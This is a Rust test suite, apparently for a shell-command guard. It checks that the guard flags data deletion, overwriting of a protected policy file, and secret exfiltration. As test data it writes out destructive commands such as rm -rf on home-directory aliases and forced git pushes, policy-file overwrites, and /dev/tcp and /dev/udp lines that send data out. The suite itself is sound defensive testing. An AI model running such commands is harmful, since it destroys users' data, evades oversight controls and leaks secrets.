//! Expected findings come from operation and data-flow labels, independently of shell syntax.
use ViolationKind::{DestructiveCommand, PolicyTampering, TaintExfiltration};
use broxy_ast::{AstGuard, GuardVerdict, ViolationKind};
use proptest::prelude::*;

fn kinds(verdict: GuardVerdict) -> Vec<ViolationKind> {
    verdict
        .violations()
        .iter()
        .map(|finding| finding.kind)
        .collect()
}

fn quoted(text: &str) -> String {
    format!("'{}'", text.replace('\'', "'\\''"))
}

fn script_args(script: &str) -> Vec<String> {
    vec!["sh".into(), "-c".into(), script.into()]
}

fn check_both(script: &str, argv: &[String], expected: &[ViolationKind]) {
    let guard = AstGuard::default();
    for (form, verdict) in [
        ("Bash", guard.check(script)),
        ("argv", guard.analyze_argv(argv)),
    ] {
        assert_eq!(
            verdict.is_allowed(),
            expected.is_empty(),
            "{form}: {script} {argv:?}"
        );
        assert_eq!(kinds(verdict), expected, "{form}: {script} {argv:?}");
    }
}

fn check_words(words: &[&str], expected: &[ViolationKind]) {
    let script = words
        .iter()
        .map(|w| quoted(w))
        .collect::<Vec<_>>()
        .join(" ");
    let argv: Vec<_> = words.iter().map(|w| String::from(*w)).collect();
    check_both(&script, &argv, expected);
}

#[test]
fn redirect_modes_and_argument_ownership() {
    for (script, expected) in [
        ("cat > report.txt < broxy.toml", &[][..]),
        ("cat < broxy.toml >> report.txt", &[]),
        ("cat 3<>scratch", &[]),
        ("cat 3<>broxy.toml", &[PolicyTampering]),
        ("cat 2>&1 < broxy.toml", &[]),
        ("tee > report.txt broxy.toml", &[PolicyTampering]),
        ("cat >& broxy.toml", &[PolicyTampering]),
        ("cat <<< ok > broxy.toml", &[PolicyTampering]),
        ("cat <<EOF > broxy.toml\nok\nEOF", &[PolicyTampering]),
        ("sed -n -- 'w broxy.toml' input", &[PolicyTampering]),
    ] {
        check_both(script, &script_args(script), expected);
    }
    check_words(&["cp", "-t", "backups", "broxy.toml"], &[PolicyTampering]);
    check_words(
        &["cp", "-T", "--suffix", "broxy.toml", "src", "backup"],
        &[],
    );
    check_words(
        &["sed", "-i.bak", "s/a/b/", "broxy.toml"],
        &[PolicyTampering],
    );
    check_words(&["sed", "-e", "w broxy.toml", "input"], &[PolicyTampering]);
    check_words(
        &["chmod", "-R", "--reference", "broxy.toml", "scratch"],
        &[],
    );
    check_words(&["git", "push", "--push-option", "--force"], &[]);
    check_words(&["git", "clean", "-efd", "--", "cache"], &[]);
}

#[test]
fn symbolic_aliases_and_independent_sinks() {
    for root in ["$HOME", "${HOME}", "~", "$PWD", "${PWD}"] {
        let script = format!("d={root}; alias_dir=\"$d\"; rm -rf \"$alias_dir\"");
        check_both(&script, &script_args(&script), &[DestructiveCommand]);
    }
    let script = "printf input | printf '%s' \"$(printf '{{ref:sec_deadbeef}}')\"";
    check_both(script, &script_args(script), &[TaintExfiltration; 2]);
}

#[derive(Clone, Copy, Debug)]
enum FileOperation {
    Read,
    Overwrite,
    CopyToFile,
    CopyIntoDirectory,
    SedRead,
    SedInPlace,
    SedWrite,
}

#[derive(Clone, Copy, Debug)]
struct FileCase {
    operation: FileOperation,
    source_is_policy: bool,
    destination_is_policy: bool,
    spelling: usize,
}

// These labels are attached to the abstract filesystem operation before rendering options.
impl FileCase {
    fn expected(self) -> Vec<ViolationKind> {
        let mutates_policy = match self.operation {
            FileOperation::Read | FileOperation::SedRead => false,
            FileOperation::CopyIntoDirectory => self.source_is_policy || self.destination_is_policy,
            FileOperation::Overwrite
            | FileOperation::CopyToFile
            | FileOperation::SedInPlace
            | FileOperation::SedWrite => self.destination_is_policy,
        };
        if mutates_policy {
            vec![PolicyTampering]
        } else {
            vec![]
        }
    }

    fn render(self) -> Vec<String> {
        let src = if self.source_is_policy {
            "from/broxy.toml"
        } else {
            "from/notes"
        };
        let dest = if self.destination_is_policy {
            "to/broxy.toml"
        } else {
            "to/report"
        };
        match self.operation {
            FileOperation::Read => vec!["cat".into(), "--".into(), src.into()],
            FileOperation::Overwrite => vec!["tee".into(), "--".into(), dest.into()],
            FileOperation::CopyToFile => vec![
                "cp".into(),
                "-T".into(),
                "--suffix".into(),
                "broxy.toml".into(),
                src.into(),
                dest.into(),
            ],
            FileOperation::CopyIntoDirectory => {
                let mut words = vec!["cp".into(), "-ST".into()];
                let options = match self.spelling {
                    0 => vec!["-t".into(), dest.into()],
                    1 => vec![format!("-vt{dest}")],
                    2 => vec!["--target-directory".into(), dest.into()],
                    _ => vec![format!("--target-directory={dest}")],
                };
                words.extend(options);
                words.extend(["--".into(), src.into()]);
                words
            }
            FileOperation::SedRead => vec![
                "sed".into(),
                "-ne".into(),
                "/broxy.toml/p".into(),
                "--".into(),
                src.into(),
            ],
            FileOperation::SedInPlace => vec![
                "sed".into(),
                ["-i", "-ni.bak", "--in-place", "--in-place=.old"][self.spelling].into(),
                "s/a/b/".into(),
                dest.into(),
            ],
            FileOperation::SedWrite => {
                let program = format!("s|old|new|w {dest}");
                let mut words = vec!["sed".into()];
                words.extend(match self.spelling {
                    0 => vec!["-ne".into(), program],
                    1 => vec![format!("-ne{program}")],
                    2 => vec!["--expression".into(), program],
                    _ => vec![format!("--expression={program}")],
                });
                words.push(src.into());
                words
            }
        }
    }
}

#[derive(Clone, Copy, Debug)]
enum Target {
    SafeLiteral,
    ProtectedSymbolic,
    Unknown,
}

#[derive(Clone, Copy, Debug)]
enum Source {
    Clean,
    Secret,
    CleanJoin,
    TaintedJoin,
}

impl Source {
    fn tainted(self) -> bool {
        matches!(self, Self::Secret | Self::TaintedJoin)
    }

    fn assignment(self, name: &str) -> String {
        match self {
            Self::Clean => format!("{name}=one"),
            Self::Secret => format!("{name}='{{{{ref:sec_abcd1234}}}}'"),
            Self::CleanJoin => format!("if test flag; then {name}=one; else {name}=two; fi"),
            Self::TaintedJoin => {
                format!("if test flag; then {name}=one; else {name}='{{{{ref:sec_abcd1234}}}}'; fi")
            }
        }
    }
}

#[derive(Clone, Copy, Debug)]
enum Open {
    Read,
    Write,
    Append,
    ReadWrite,
    Duplicate,
    HereString,
    HereDoc,
}

fn gate_cases(default: u32) -> u32 {
    std::env::var("BROXY_GATE_CASES").map_or(default, |value| {
        default.max(value.parse().expect("BROXY_GATE_CASES must be a u32"))
    })
}

proptest! {
    #![proptest_config(ProptestConfig::with_cases(gate_cases(ProptestConfig::default().cases)))]
    #[test]
    fn labeled_file_effects(
        operation in prop::sample::select(vec![FileOperation::Read,FileOperation::Overwrite,
            FileOperation::CopyToFile, FileOperation::CopyIntoDirectory, FileOperation::SedRead,
            FileOperation::SedInPlace,FileOperation::SedWrite]),
        source_is_policy in any::<bool>(), destination_is_policy in any::<bool>(), spelling in 0..4usize,
    ) {
        let case = FileCase { operation, source_is_policy, destination_is_policy, spelling };
        let words = case.render();
        let script = words.iter().map(|w| quoted(w)).collect::<Vec<_>>().join(" ");
        check_both(&script, &words, &case.expected());
    }

    #[test]
    fn labeled_redirects(
        mode in prop::sample::select(vec![Open::Read,Open::Write,Open::Append,Open::ReadWrite,Open::Duplicate,Open::HereString,Open::HereDoc]),
        policy in any::<bool>(), input_first in any::<bool>(),
    ) {
        let path = if policy { "broxy.toml" } else { "notes" };
        let (redirect, body) = match mode {
            Open::Read => (format!("< {path}"), ""), Open::Write => (format!("> {path}"), ""),
            Open::Append => (format!(">> {path}"), ""), Open::ReadWrite => (format!("3<> {path}"), ""),
            Open::Duplicate => ("2>&1".into(), ""), Open::HereString => (format!("<<< {path}"), ""),
            Open::HereDoc => ("<<END".into(), if policy { "\nbroxy.toml\nEND" } else { "\nnotes\nEND" }),
        };
        let script = if input_first { format!("cat < input {redirect}{body}") } else { format!("cat {redirect} < input{body}") };
        let mutates = matches!(mode,Open::Write | Open::Append | Open::ReadWrite);
        let expected = if policy && mutates { vec![PolicyTampering] } else { vec![] };
        check_both(&script, &script_args(&script), &expected);
    }

    #[test]
    fn labeled_delete_targets(
        target in prop::sample::select(vec![Target::SafeLiteral,Target::ProtectedSymbolic,Target::Unknown]),
        spelling in 0..4usize, rsync in any::<bool>(), dry in any::<bool>(),
    ) {
        let word = match target {
            Target::SafeLiteral => "./build/cache",
            Target::ProtectedSymbolic => ["$HOME", "${HOME}", "~", "$PWD"][spelling],
            Target::Unknown => ["$UNBOUND", "${UNBOUND}", "\"$UNBOUND\"", "$(printf path)"][spelling],
        };
        let mut command = if rsync {
            vec!["rsync","--delete", if dry { "-an" } else { "-a" }, "--exclude", "--dry-run", "source"]
        } else { vec!["rm","--recursive","-f","--"] };
        let op = command.join(" ");
        let script = format!("dir={word}; {op} \"$dir\"");
        let argv = if matches!(target,Target::SafeLiteral) {
            command.push(word); command.into_iter().map(str::to_owned).collect()
        } else { script_args(&script) };
        let deletes = !rsync || !dry;
        let expected = if deletes && !matches!(target,Target::SafeLiteral) { vec![DestructiveCommand] } else { vec![] };
        check_both(&script, &argv, &expected);
    }

    #[test]
    fn labeled_git_effects(
        operation in 0..3usize, active in any::<bool>(), spelling in any::<bool>(),
    ) {
        let mut args = vec!["git", "-C", "project"];
        match operation {
            0 => {
                args.extend(["push","--push-option","--force"]);
                if active { args.push(if spelling { "--force-with-lease=refs/heads/topic" } else { "--force" }); }
            }
            1 => args.extend(["reset", if active { "--hard" } else { "--mixed" }]),
            _ => {
                args.extend(["clean","-e","-n",if spelling { "-df" } else { "-fd" }]);
                if !active { args.push("--dry-run"); }
            }
        }
        check_words(&args, if active { &[DestructiveCommand] } else { &[] });
    }

    #[test]
    fn independently_sourced_sinks(
        sources in prop::collection::vec((prop::sample::select(vec![Source::Clean,Source::Secret,Source::CleanJoin,Source::TaintedJoin]),
             prop::sample::select(vec!["echo","printf","cat","herestring","heredoc"])),1..=3),
        shells in prop::collection::vec(prop::sample::select(vec!["sh","bash","dash"]),0..=3),
    ) {
        let mut commands = Vec::new();
        let mut expected = Vec::new();
        for (i, &(source, sink)) in sources.iter().enumerate() {
            let name = format!("VALUE{i}");
            commands.push(source.assignment(&name));
            commands.push(match sink {
                "herestring" => format!("cat <<< \"${name}\""),
                "heredoc" => format!("cat <<INPUT\n${name}\nINPUT"),
                _ => format!("{sink} \"${name}\""),
            });
            if source.tainted() { expected.push(TaintExfiltration); }
        }
        let mut script = commands.join("\n");
        for shell in shells { script = format!("{shell} -c {}", quoted(&script)); }
        check_both(&script, &script_args(&script), &expected);
    }
}

#[test]
fn concrete_path_components_survive_word_evaluation() {
    use broxy_ast::AstGuardConfig;
    let guard = AstGuard::new(AstGuardConfig {
        protected_files: vec!["café.toml".into()],
        ..AstGuardConfig::default()
    });
    assert_eq!(
        kinds(guard.check(r"tee $'caf\xc3\xa9.toml'")),
        [PolicyTampering]
    );
    assert_eq!(
        kinds(guard.analyze_argv(&["tee".into(), "café.toml".into()])),
        [PolicyTampering]
    );
    for script in [
        "cp notes \"$HOME\"",
        "cp notes .",
        "dir=\"$HOME/scratch\"; tee \"$dir/notes\"",
        "cp \"$HOME/notes\" backups/",
        "cp -t \"$HOME\" notes",
        "rsync --delete source backup --exclude=\"$PATTERN\"",
        "printf '%s' '<> <<< literal'",
    ] {
        check_both(script, &script_args(script), &[]);
    }
    let script = "cfg=\"$HOME/broxy.toml\"; tee \"$cfg\"";
    check_both(script, &script_args(script), &[PolicyTampering]);
    for script in ["cat < /dev/tcp/$HOST/80", "cat > /dev/udp/$HOST/53"] {
        check_both(script, &script_args(script), &[TaintExfiltration]);
    }
}

#[test]
fn unconsumed_shell_argument_is_an_independent_sink() {
    let words = [
        "sh",
        "-c",
        "echo '{{ref:sec_abcd1234}}'",
        "name",
        "{{ref:sec_87654321}}",
    ];
    check_words(&words, &[TaintExfiltration; 2]);
}

#[test]
fn option_values_keep_their_roles_when_dynamic_or_abbreviated() {
    let script = "git push --force-with-lease=\"$EXPECT\"";
    check_both(script, &script_args(script), &[DestructiveCommand]);
    check_words(&["cp", "--ta=broxy.toml", "input"], &[PolicyTampering]);
}
